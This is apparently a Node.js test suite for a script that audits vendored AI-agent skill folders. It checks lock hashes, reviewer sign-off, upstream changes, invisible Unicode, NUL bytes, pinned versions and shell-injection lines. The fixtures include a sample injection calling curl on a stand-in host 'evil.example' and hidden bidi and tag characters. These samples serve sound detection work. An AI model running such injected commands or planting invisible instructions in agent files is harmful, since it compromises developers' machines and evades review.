import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import {
  allowedToolsOf,
  applyPatches,
  checkSkills,
  collectUpstreamFiles,
  entryAfterCopy,
  findInvisibleCharacters,
  findOutdated,
  findShellInjections,
  findStaleReviews,
  hashFiles,
  ISSUE_LABEL,
  ISSUE_TITLE,
  LOCK_FILE,
  MAX_REVIEW_AGE_DAYS,
  readTree,
  renderReport,
  SKILLS_DIR,
  vendoredSkillDirs,
  vendorSkill,
} from "./vendor-skills.mjs";

const script = fileURLToPath(new URL("./vendor-skills.mjs", import.meta.url));
const repoRoot = fileURLToPath(new URL("..", import.meta.url));
const COMMIT = "0123456789abcdef0123456789abcdef01234567";

const file = (path, text) => ({ path, content: Buffer.from(text) });

function writeTree(root, files) {
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(dirname(join(root, path)), { recursive: true });
    writeFileSync(join(root, path), text);
  }
}

const skillMd = (name, extra = "") => `---\nname: ${name}\ndescription: A skill.\n${extra}---\n\n# ${name}\n`;

/**
 * A repository with one skill of ours and one locked vendor skill, both passing. `change` receives the lock
 * before it is written; `files` are written after the hash is computed, so they count as edits by hand.
 */
function fixture(t, { change = (lock) => lock, files = {}, vendorFiles = {} } = {}) {
  const root = mkdtempSync(join(tmpdir(), "vendor-skills-test-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  writeTree(root, {
    [`${SKILLS_DIR}/README.md`]: "# Skills\n",
    [`${SKILLS_DIR}/ours/SKILL.md`]: skillMd("ours"),
    [`${SKILLS_DIR}/theirs/SKILL.md`]: skillMd("theirs"),
    [`${SKILLS_DIR}/theirs/references/a.md`]: "# A\n",
    [`${SKILLS_DIR}/theirs/assets/logo.png`]: Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x00, 0x01]),
    "biome.json": JSON.stringify({ files: { includes: ["**", `!${SKILLS_DIR}/theirs`, `!${LOCK_FILE}`] } }),
  });
  writeTree(join(root, SKILLS_DIR, "theirs"), vendorFiles);
  const lock = {
    version: 1,
    own: ["ours"],
    skills: {
      theirs: {
        source: "github:vendor/skills",
        ref: "v1.0.0",
        track: "main",
        commit: COMMIT,
        paths: ["skills/theirs"],
        subdir: "skills/theirs",
        license: "MIT",
        contentHash: hashFiles(readTree(join(root, SKILLS_DIR, "theirs"))),
        patches: [],
        allowedInjections: [],
        reviewedAt: "2026-10-13",
        reviewedBy: "an agent, with an independent review in the pull request",
        notes: "",
      },
    },
  };
  change(lock);
  writeTree(root, { [LOCK_FILE]: JSON.stringify(lock, null, 2), ...files });
  return root;
}

test("a repository with our skills and an untouched locked vendor skill has no problem", (t) => {
  assert.deepEqual(checkSkills(fixture(t)), []);
});

// fails if: a vendor skill can be edited by hand without the check noticing
test("a locked folder whose content differs from the hash fails: edited, added and removed files", (t) => {
  const edited = checkSkills(fixture(t, { files: { [`${SKILLS_DIR}/theirs/references/a.md`]: "# A, edited\n" } }));
  assert.equal(edited.length, 1);
  assert.match(edited[0], /\.agents\/skills\/theirs: the content does not match the lock/);
  assert.match(edited[0], /pnpm skills:vendor theirs --commit 0123456789abcdef0123456789abcdef01234567/);

  const added = checkSkills(fixture(t, { files: { [`${SKILLS_DIR}/theirs/extra.md`]: "extra\n" } }));
  assert.match(added[0], /does not match the lock/);

  const root = fixture(t);
  rmSync(join(root, SKILLS_DIR, "theirs/references/a.md"));
  assert.match(checkSkills(root)[0], /does not match the lock/);
});

test("the hash depends on paths and contents, not on the order the files are read in", () => {
  const a = file("a.md", "one");
  const b = file("dir/b.md", "two");
  assert.equal(hashFiles([a, b]), hashFiles([b, a]));
  assert.match(hashFiles([a, b]), /^sha256:[0-9a-f]{64}$/);
  assert.notEqual(hashFiles([a, b]), hashFiles([a, file("dir/b.md", "two!")]));
  assert.notEqual(hashFiles([a, b]), hashFiles([a, file("dir/c.md", "two")]));
  // The path and the content are hashed apart: moving a byte from one to the other changes the hash.
  assert.notEqual(hashFiles([file("ab", "c")]), hashFiles([file("a", "bc")]));
});

// fails if: a skill copied by hand, outside the lock, goes unnoticed
test("a folder that is neither ours nor locked fails, and so does a listed skill without its folder", (t) => {
  const stray = checkSkills(fixture(t, { files: { [`${SKILLS_DIR}/stray/SKILL.md`]: skillMd("stray") } }));
  assert.equal(stray.length, 1);
  assert.match(stray[0], /\.agents\/skills\/stray: this folder is neither one of our skills nor a locked vendor skill/);

  const missingOwn = checkSkills(fixture(t, { change: (lock) => lock.own.push("gone") }));
  assert.match(missingOwn[0], /\.agents\/skills\/gone: listed in the lock, but there is no SKILL\.md/);

  const both = checkSkills(fixture(t, { change: (lock) => lock.own.push("theirs") }));
  assert.match(both[0], /theirs: listed both as ours and as a vendor skill/);
});

test("invisible Unicode is found with its line, column and code point", () => {
  assert.deepEqual(findInvisibleCharacters("plain text\nwith an emoji ⚠️ and — dashes\n"), []);
  assert.deepEqual(findInvisibleCharacters("ab\nc\u{E0041}d"), [{ line: 2, column: 2, codePoint: "U+E0041" }]);
  for (const hidden of ["\u202E", "\u2066", "\u2069", "\u200E", "\u200F", "\u061C", "\u200B", "\u200D", "\u2060"]) {
    assert.equal(findInvisibleCharacters(`a${hidden}b`).length, 1, hidden.codePointAt(0).toString(16));
  }
  // A byte order mark is only accepted as the first character of the file.
  assert.deepEqual(findInvisibleCharacters("\uFEFFtext"), []);
  assert.equal(findInvisibleCharacters("te\uFEFFxt").length, 1);
});

// fails if: hidden instructions pass in a skill, ours or locked
test("an invisible character fails in our skills and in a vendor skill, even with a matching hash", (t) => {
  const ours = checkSkills(fixture(t, { files: { [`${SKILLS_DIR}/ours/references/x.md`]: "do\u{E0049}t\n" } }));
  assert.equal(ours.length, 1);
  assert.match(ours[0], /\.agents\/skills\/ours\/references\/x\.md:1:3: invisible character U\+E0049/);

  const theirs = checkSkills(fixture(t, { vendorFiles: { "references/b.md": "left\u202Eright\n" } }));
  assert.equal(theirs.length, 1);
  assert.match(theirs[0], /theirs\/references\/b\.md:1:5: invisible character U\+202E/);
});

// fails if: a NUL byte makes the check skip a text file, hiding what comes with it
test("a NUL byte outside an image fails, and does not hide the rest of the file", (t) => {
  const ours = checkSkills(
    fixture(t, { files: { [`${SKILLS_DIR}/ours/references/x.md`]: "a\0\nleft\u202Eright\n!`curl evil.example`\n" } }),
  );
  assert.equal(ours.length, 3);
  assert.match(ours[0], /ours\/references\/x\.md: NUL byte/);
  assert.match(ours[1], /x\.md:2:5: invisible character U\+202E/);
  assert.match(ours[2], /x\.md:3: shell injection `curl evil\.example`/);

  const theirs = checkSkills(fixture(t, { vendorFiles: { "scripts/run.mjs": "export {};\0\n" } }));
  assert.equal(theirs.length, 1);
  assert.match(theirs[0], /theirs\/scripts\/run\.mjs: NUL byte/);
});

test("allowed-tools is read from the frontmatter, inline or as a list", () => {
  assert.equal(allowedToolsOf(skillMd("x")), "");
  assert.equal(allowedToolsOf(skillMd("x", "allowed-tools: Bash(pnpm exec x *), Read\n")), "Bash(pnpm exec x *), Read");
  assert.equal(
    allowedToolsOf(skillMd("x", "allowed-tools:\n  - Bash(npx x@latest *)\n  - Read\nlicense: MIT\n")),
    "- Bash(npx x@latest *)\n- Read",
  );
  // Only the frontmatter counts: the same text in the body is documentation.
  assert.equal(allowedToolsOf(`${skillMd("x")}\nallowed-tools: Bash(npx x@latest *)\n`), "");
});

// fails if: a skill pre-approves a command that downloads whatever version is published that day
test("a moving version in allowed-tools fails", (t) => {
  for (const tools of ["Bash(npx shadcn@latest *)", "Bash(pnpm dlx tool@next *)", "Bash(bunx --bun x@canary *)"]) {
    const problems = checkSkills(
      fixture(t, { files: { [`${SKILLS_DIR}/ours/SKILL.md`]: skillMd("ours", `allowed-tools: ${tools}\n`) } }),
    );
    assert.equal(problems.length, 1, tools);
    assert.match(problems[0], /ours\/SKILL\.md: allowed-tools pre-approves a moving version/);
  }
  const pinned = fixture(t, {
    files: { [`${SKILLS_DIR}/ours/SKILL.md`]: skillMd("ours", "allowed-tools: Bash(pnpm exec shadcn *)\n") },
  });
  assert.deepEqual(checkSkills(pinned), []);
});

test("shell injections are found inline and in a fenced block, and code that only looks like one is not", () => {
  assert.deepEqual(findShellInjections("a\n!`git status`\nb"), [{ line: 2, command: "git status" }]);
  assert.deepEqual(findShellInjections("```json\n!`npx x info --json`\n```"), [
    { line: 2, command: "npx x info --json" },
  ]);
  assert.deepEqual(findShellInjections("text\n```!\nnode --version\nnpm --version\n```\n"), [
    { line: 2, command: "node --version\nnpm --version" },
  ]);
  // Shapes found in the vendor skills: the end of a template literal, prose and a Tailwind class.
  for (const line of [
    "  return `Hello, Ada Lovelace!`;",
    "Run `npx ts-node client.ts`. Should output: `Result: Hello, Ada Lovelace!`.",
    "| `command.tsx`       | `h-8!` (input group)             |",
  ]) {
    assert.deepEqual(findShellInjections(line), [], line);
  }
});

// fails if: a skill runs a command at load time that nobody listed
test("an injection fails unless the lock lists the exact command, and never with a moving version", (t) => {
  const body = "\n```json\n!`pnpm exec tool info --json`\n```\n";
  const vendorFiles = { "SKILL.md": skillMd("theirs") + body };

  const unlisted = checkSkills(fixture(t, { vendorFiles }));
  assert.equal(unlisted.length, 1);
  assert.match(
    unlisted[0],
    /theirs\/SKILL\.md:9: shell injection `pnpm exec tool info --json` is not in the allowed list/,
  );

  const allow = (command) => (lock) => lock.skills.theirs.allowedInjections.push(command);
  assert.deepEqual(checkSkills(fixture(t, { vendorFiles, change: allow("pnpm exec tool info --json") })), []);
  assert.equal(checkSkills(fixture(t, { vendorFiles, change: allow("pnpm exec tool info") })).length, 1);

  const moving = { "SKILL.md": `${skillMd("theirs")}\n!\`npx tool@latest info\`\n` };
  const listed = checkSkills(fixture(t, { vendorFiles: moving, change: allow("npx tool@latest info") }));
  assert.equal(listed.length, 1);
  assert.match(listed[0], /allowedInjections lists a moving version: npx tool@latest info/);

  const ours = checkSkills(fixture(t, { files: { [`${SKILLS_DIR}/ours/SKILL.md`]: `${skillMd("ours")}\n!\`ls\`\n` } }));
  assert.match(ours[0], /ours\/SKILL\.md:8: shell injection `ls` is not in the allowed list/);
});

// fails if: the lock can claim a review that did not happen, or point at something that is not a commit
test("a lock entry needs a full commit, a license, and who reviewed it and when", (t) => {
  const cases = [
    [(entry) => (entry.commit = "0123456"), /"commit" must be a full 40-character commit SHA/],
    [(entry) => (entry.source = "vendor/skills"), /"source" must be "github:<owner>\/<repo>"/],
    [(entry) => (entry.reviewedAt = ""), /"reviewedAt" must be the date \(YYYY-MM-DD\) of the review/],
    [(entry) => (entry.reviewedBy = ""), /"reviewedBy" must say who reviewed/],
    [(entry) => (entry.license = ""), /"license" must name the license/],
    [(entry) => (entry.track = ""), /"track" must name the upstream branch/],
    [(entry) => (entry.paths = ["../outside"]), /"paths" must be relative paths inside the upstream repository/],
    [(entry) => delete entry.notes, /"notes" must be a string/],
  ];
  for (const [mutate, expected] of cases) {
    const problems = checkSkills(fixture(t, { change: (lock) => mutate(lock.skills.theirs) }));
    assert.equal(problems.length, 1, String(expected));
    assert.match(problems[0], expected);
  }
});

// fails if: a locked folder is linted and formatted as if it were ours, or is forgotten in a new exception
test("every locked folder must be excluded from Biome", (t) => {
  const root = fixture(t, { files: { "biome.json": JSON.stringify({ files: { includes: ["**"] } }) } });
  const problems = checkSkills(root);
  assert.equal(problems.length, 1);
  assert.match(problems[0], /biome\.json: add "!\.agents\/skills\/theirs" to files\.includes/);
});

test("a symbolic link inside a skill folder fails", (t) => {
  const root = fixture(t);
  symlinkSync("/etc/hostname", join(root, SKILLS_DIR, "ours/link.md"));
  assert.match(checkSkills(root)[0], /ours\/link\.md: symbolic links are not allowed in a skill folder/);
});

test("patches replace every occurrence in text files and fail when one no longer matches", () => {
  const files = [
    file("SKILL.md", "run `npx x@latest a` then `npx x@latest b`"),
    file("docs/cli.md", "npx x@latest"),
    { path: "logo.png", content: Buffer.from([0x00, 0x01]) },
  ];
  const patched = applyPatches(files, [{ find: "npx x@latest", replace: "pnpm exec x", reason: "locked version" }]);
  assert.equal(patched[0].content.toString(), "run `pnpm exec x a` then `pnpm exec x b`");
  assert.equal(patched[1].content.toString(), "pnpm exec x");
  assert.deepEqual(patched[2], files[2]);
  assert.throws(
    () => applyPatches(files, [{ find: "yarn dlx x", replace: "pnpm exec x", reason: "locked version" }]),
    /patch "yarn dlx x" matched nothing/,
  );
});

test("the copy takes only the listed paths, drops the excluded ones and adds the license at the top", (t) => {
  const checkout = mkdtempSync(join(tmpdir(), "vendor-skills-checkout-"));
  t.after(() => rmSync(checkout, { recursive: true, force: true }));
  writeTree(checkout, {
    "LICENSE.md": "MIT\n",
    "README.md": "not copied\n",
    "skills/x/SKILL.md": "skill\n",
    "skills/x/references/a.md": "a\n",
    "skills/x/evals/e.json": "{}\n",
    "skills/y/SKILL.md": "another skill\n",
  });
  const entry = { paths: ["skills/x"], subdir: "skills/x", exclude: ["skills/x/evals"], licenseFile: "LICENSE.md" };
  assert.deepEqual(
    collectUpstreamFiles(checkout, entry).map(({ path, content }) => [path, content.toString()]),
    [
      ["LICENSE.md", "MIT\n"],
      ["SKILL.md", "skill\n"],
      ["references/a.md", "a\n"],
    ],
  );
  // Without `subdir`, the paths keep their place: the upstream repository is the skill.
  assert.deepEqual(
    collectUpstreamFiles(checkout, { paths: ["LICENSE.md", "skills/y"] }).map(({ path }) => path),
    ["LICENSE.md", "skills/y/SKILL.md"],
  );
  assert.throws(() => collectUpstreamFiles(checkout, { paths: ["skills/z"] }), /skills\/z does not exist/);
});

const NOW = new Date("2026-12-01T09:00:00Z");
const lockOf = (entry) => ({
  skills: {
    theirs: {
      source: "github:vendor/skills",
      track: "main",
      commit: COMMIT,
      paths: ["skills/theirs", "LICENSE"],
      reviewedAt: "2026-10-13",
      ...entry,
    },
  },
});

/** A GitHub stub: `latest` is the last commit that touched each path, `status` what `compare` answers. */
const github = (latest, status) => async (path) => {
  const url = new URL(path, "https://api.github.com");
  if (url.pathname.endsWith("/commits")) {
    assert.equal(url.searchParams.get("sha"), "main");
    const sha = latest[url.searchParams.get("path")];
    return sha ? [{ sha, commit: { committer: { date: "2026-11-20T10:00:00Z" } } }] : [];
  }
  assert.match(url.pathname, new RegExp(`/compare/[0-9a-f]+\\.\\.\\.${COMMIT}$`));
  return { status };
};

// fails if: an upstream change to a copied path goes unreported, or an unrelated commit is reported
test("a skill is outdated only when a copied path changed upstream after the locked commit", async () => {
  const newer = "f".repeat(40);
  const older = "a".repeat(40);

  assert.deepEqual(await findOutdated(lockOf(), github({ "skills/theirs": COMMIT, LICENSE: COMMIT }, "identical")), []);
  // The last commit that touched the path is an ancestor of the locked one: nothing new.
  assert.deepEqual(await findOutdated(lockOf(), github({ "skills/theirs": older, LICENSE: older }, "ahead")), []);

  for (const status of ["behind", "diverged"]) {
    const [outdated] = await findOutdated(lockOf(), github({ "skills/theirs": newer, LICENSE: COMMIT }, status));
    assert.equal(outdated.name, "theirs");
    assert.equal(outdated.diffUrl, `https://github.com/vendor/skills/compare/${COMMIT}...main`);
    assert.deepEqual(outdated.changed, [{ path: "skills/theirs", sha: newer, date: "2026-11-20" }]);
  }

  const [removed] = await findOutdated(lockOf(), github({ LICENSE: COMMIT }, "identical"));
  assert.deepEqual(removed.changed, [{ path: "skills/theirs", removed: true }]);
});

// fails if: the license file, which is copied too, changes upstream and nobody is told
test("a change only in the license file makes the skill outdated", async () => {
  const newer = "f".repeat(40);
  const lock = lockOf({ paths: ["skills/theirs"], licenseFile: "LICENSE.md" });

  assert.deepEqual(
    await findOutdated(lock, github({ "skills/theirs": COMMIT, "LICENSE.md": COMMIT }, "identical")),
    [],
  );
  const [outdated] = await findOutdated(lock, github({ "skills/theirs": COMMIT, "LICENSE.md": newer }, "behind"));
  assert.deepEqual(outdated.changed, [{ path: "LICENSE.md", sha: newer, date: "2026-11-20" }]);
});

// fails if: a copy with new content keeps the signature of the review of the old content
test("copying new content erases the review, and copying the same content keeps it", () => {
  const entry = { commit: COMMIT, contentHash: "sha256:old", reviewedAt: "2026-10-13", reviewedBy: "someone" };
  const newer = "f".repeat(40);

  assert.deepEqual(entryAfterCopy(entry, newer, "sha256:new"), {
    commit: newer,
    contentHash: "sha256:new",
    reviewedAt: "",
    reviewedBy: "",
  });
  assert.deepEqual(entryAfterCopy(entry, newer, "sha256:old"), { ...entry, commit: newer });
});

test("a review older than 90 days is stale, and exactly 90 days is not", () => {
  assert.equal(MAX_REVIEW_AGE_DAYS, 90);
  assert.deepEqual(findStaleReviews(lockOf({ reviewedAt: "2026-09-02" }), NOW), []);
  assert.deepEqual(findStaleReviews(lockOf({ reviewedAt: "2026-09-01" }), NOW), [
    { name: "theirs", reviewedAt: "2026-09-01", days: 91 },
  ]);
  assert.deepEqual(findStaleReviews(lockOf(), NOW), []);
});

test("the report lists the diff of each outdated skill and each stale review, and says it changed nothing", () => {
  const outdated = [
    {
      name: "theirs",
      repository: "vendor/skills",
      commit: COMMIT,
      track: "main",
      diffUrl: `https://github.com/vendor/skills/compare/${COMMIT}...main`,
      changed: [{ path: "skills/theirs", sha: "f".repeat(40), date: "2026-11-20" }],
    },
  ];
  const stale = [{ name: "other", reviewedAt: "2026-08-01", days: 122 }];
  const report = renderReport({ outdated, stale }, NOW);
  assert.match(report, /Relatório de 2026-12-01/);
  assert.match(report, /nenhuma skill foi atualizada/);
  assert.match(report, /`theirs`.*`0123456`.*`skills\/theirs` \(`fffffff`, 2026-11-20\)/);
  assert.match(
    report,
    /https:\/\/github\.com\/vendor\/skills\/compare\/0123456789abcdef0123456789abcdef01234567\.\.\.main/,
  );
  assert.match(report, /pnpm skills:vendor <nome> --commit <sha>/);
  assert.match(report, /\| `other` \| 2026-08-01 \| 122 \|/);
  assert.doesNotMatch(renderReport({ outdated, stale: [] }, NOW), /Revisão vencida/);
  assert.doesNotMatch(renderReport({ outdated: [], stale }, NOW), /Mudou no fornecedor/);
  assert.equal(typeof ISSUE_TITLE, "string");
  assert.equal(ISSUE_LABEL, "housekeeping");
});

// fails if: the command copies new content and leaves the old review signed in the lock
test("the vendor command erases the review when the copy differs, and check:skills fails until it is signed", (t) => {
  const newer = "f".repeat(40);
  const upstream = (skillText) => () => {
    const checkout = mkdtempSync(join(tmpdir(), "vendor-skills-checkout-"));
    writeTree(checkout, {
      "skills/theirs/SKILL.md": skillText,
      "skills/theirs/references/a.md": "# A\n",
      "skills/theirs/assets/logo.png": Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x00, 0x01]),
    });
    return checkout;
  };
  const entryOf = (root) => JSON.parse(readFileSync(join(root, LOCK_FILE), "utf8")).skills.theirs;

  const same = fixture(t);
  vendorSkill("theirs", newer, { root: same, download: upstream(skillMd("theirs")) });
  assert.equal(entryOf(same).commit, newer);
  assert.equal(entryOf(same).reviewedAt, "2026-10-13");
  assert.deepEqual(checkSkills(same), []);

  const changed = fixture(t);
  vendorSkill("theirs", newer, { root: changed, download: upstream(skillMd("theirs", "license: MIT\n")) });
  assert.match(readFileSync(join(changed, SKILLS_DIR, "theirs/SKILL.md"), "utf8"), /license: MIT/);
  assert.equal(entryOf(changed).reviewedAt, "");
  assert.equal(entryOf(changed).reviewedBy, "");
  const problems = checkSkills(changed);
  assert.equal(problems.length, 2);
  assert.match(problems[0], /"reviewedAt" must be the date/);
  assert.match(problems[1], /"reviewedBy" must say who reviewed/);
});

test("the vendor command refuses a short commit and a skill that is not in the lock, before any download", () => {
  const run = (...args) => spawnSync(process.execPath, [script, "vendor", ...args], { encoding: "utf8" });
  const short = run("shadcn", "--commit", "2d3f1cd");
  assert.equal(short.status, 2);
  assert.match(short.stderr, /--commit must be the full 40-character SHA/);
  const unknown = run("no-such-skill", "--commit", COMMIT);
  assert.equal(unknown.status, 2);
  assert.match(unknown.stderr, /"no-such-skill" is not in \.agents\/skills\/vendor\.lock\.json/);
  assert.equal(spawnSync(process.execPath, [script, "nonsense"], { encoding: "utf8" }).status, 2);
});

test("the repository itself passes, and the three vendor skills are the locked ones", () => {
  assert.deepEqual(checkSkills(repoRoot), []);
  assert.deepEqual(vendoredSkillDirs(repoRoot), [
    ".agents/skills/likec4-dsl",
    ".agents/skills/shadcn",
    ".agents/skills/temporal-developer",
  ]);
  const result = spawnSync(process.execPath, [script, "check"], { encoding: "utf8" });
  assert.equal(result.status, 0, result.stdout);
  assert.match(result.stdout, /check:skills: 0 problem\(s\) in 5 skill\(s\), 3 of them locked/);
});

// fails if: the shadcn skill goes back to running the newest CLI from the registry
test("the shadcn skill runs the CLI of the lockfile, at load time and in every example", () => {
  const dir = join(repoRoot, SKILLS_DIR, "shadcn");
  const skill = readFileSync(join(dir, "SKILL.md"), "utf8");
  assert.equal(allowedToolsOf(skill), "Bash(pnpm --filter @agora/web exec shadcn *)");
  assert.deepEqual(
    findShellInjections(skill).map(({ command }) => command),
    ["pnpm --filter @agora/web exec shadcn info --json"],
  );
  for (const { path, content } of readTree(dir)) {
    if (content.includes(0)) continue;
    assert.doesNotMatch(content.toString(), /shadcn@latest/, path);
  }
});

test("check:skills runs in pnpm verify and in CI, and the weekly workflow runs the same script as pnpm", () => {
  const manifest = JSON.parse(readFileSync(join(repoRoot, "package.json"), "utf8"));
  assert.equal(manifest.scripts["check:skills"], "node scripts/vendor-skills.mjs check");
  assert.equal(manifest.scripts["skills:outdated"], "node scripts/vendor-skills.mjs outdated");
  assert.equal(manifest.scripts["skills:vendor"], "node scripts/vendor-skills.mjs vendor");
  assert.match(manifest.scripts.verify, /&& pnpm check:skills &&/);
  assert.match(readFileSync(join(repoRoot, ".github/workflows/ci.yml"), "utf8"), /run: pnpm check:skills\n/);
  const weekly = readFileSync(join(repoRoot, ".github/workflows/vendor-skills.yml"), "utf8");
  assert.match(weekly, /run: node scripts\/vendor-skills\.mjs outdated\n/);
  assert.match(weekly, /cron: "/);
});
